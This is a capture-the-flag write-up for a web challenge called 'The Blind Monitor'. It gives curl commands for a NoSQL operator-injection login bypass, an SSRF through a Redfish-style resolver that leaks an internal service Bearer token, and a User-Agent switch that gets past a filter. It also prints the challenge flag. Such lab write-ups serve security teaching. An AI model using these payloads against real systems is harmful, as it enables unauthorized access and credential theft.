# The Blind Monitor
category: Web
board: Web
points: 100
author:
file: none
flag: RAITCTF{7h3_8l1nd_M0n170r-c5z8QmRGI9BNgwsq1hONa9FFmxCtSZfcS3C3qC6QZ5QI2rpB}

## Description
A single machine running the AetherWatch Operations Portal, a web application served on port 5000. The machine was marked solved by the time of writing, with no live address.

## Solution
### Overview
The portal is a monitoring app whose login API trusts JSON input. We bypass it with a NoSQL operator injection to land as an operator. A restricted incident record then asks for a hardware service authorization token we do not have. A Redfish-style resolver accepts full URLs, so we point it at an internal loopback callback and let the server leak the integration service's Bearer token. Presenting that token to the vault releases the sealed record and the flag.

### 1. Reach the app with a browser User-Agent
The target rejects a raw curl User-Agent with 403 Forbidden. Sending a normal browser User-Agent returns 200 and the page titled AetherWatch, Operations Portal. Its login script posts to `/api/crimsonfox/login`.

### 2. Bypass the login with NoSQL injection
The login API expects JSON `username` and `password`. Instead of strings we send MongoDB operators. `{"$ne": null}` is true for any stored value, so the query matches the first user without a password.

```bash
curl -A "$UA" -c cookies.txt -H 'Content-Type: application/json' \
  -d '{"username":{"$ne":null},"password":{"$ne":null}}' \
  "$BASE/api/crimsonfox/login"
```

The response is `{"status":"authenticated", ... "role":"operator", "username":"operator"}` and saves a session cookie.

![NoSQL $ne payload authenticating as the operator user on the login API. | Confirms the auth bypass and gives the session cookie later steps rely on.](../assets/Web - The Blind Monitor/01-nosql-login.jpg)

### 3. Find what guards the flag
With the cookie, `GET /api/obsidianbear/incident` returns a restricted record for incident AG-IR-2026-117 whose note asks us to present the hardware service authorization to retrieve the sealed record. Resolving `/redfish/v1/EventService` through `/api/blackraven/redfish/resolve` returns a `Destination` of `http://127.0.0.1:9009/redfish/callback`, an internal loopback address.

![The restricted incident record and the EventService resolve showing the internal callback destination. | Tells us a service token is required and exposes the internal callback to target.](../assets/Web - The Blind Monitor/02-restricted-callback.jpg)

### 4. SSRF the resolver to leak the token
The resolver accepts a full `http://` URL, not only `/redfish/...` paths. We point it at the internal callback, which the server fetches on our behalf and which echoes the request headers back.

```bash
curl -A "$UA" -b cookies.txt -H 'Content-Type: application/json' \
  -d '{"resource":"http://127.0.0.1:9009/redfish/callback"}' \
  "$BASE/api/blackraven/redfish/resolve"
```

The `upstream_response.received.authorization` field returns a `Bearer svc-...` token carried by the integration service.

![The SSRF resolve returning the integration service Bearer token in the echoed headers. | The leaked service token is the hardware authorization the vault demands.](../assets/Web - The Blind Monitor/03-ssrf-token.jpg)

### 5. Release the sealed record
We present the token to the vault, which returns the per-team flag.

```bash
curl -A "$UA" -b cookies.txt -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' -d '{}' \
  "$BASE/api/obsidianbear/vault"
```

![Presenting the Bearer token to the ObsidianBear vault to release the sealed incident record. | The vault returns the flag once the leaked service token is supplied.](../assets/Web - The Blind Monitor/04-flag.jpg)

### Traps
- A raw curl User-Agent gets 403, so early requests look like the host is down until a browser User-Agent is set.
- The resolver looks like a plain Redfish path lookup, but it fetches arbitrary URLs, which is the whole bug.
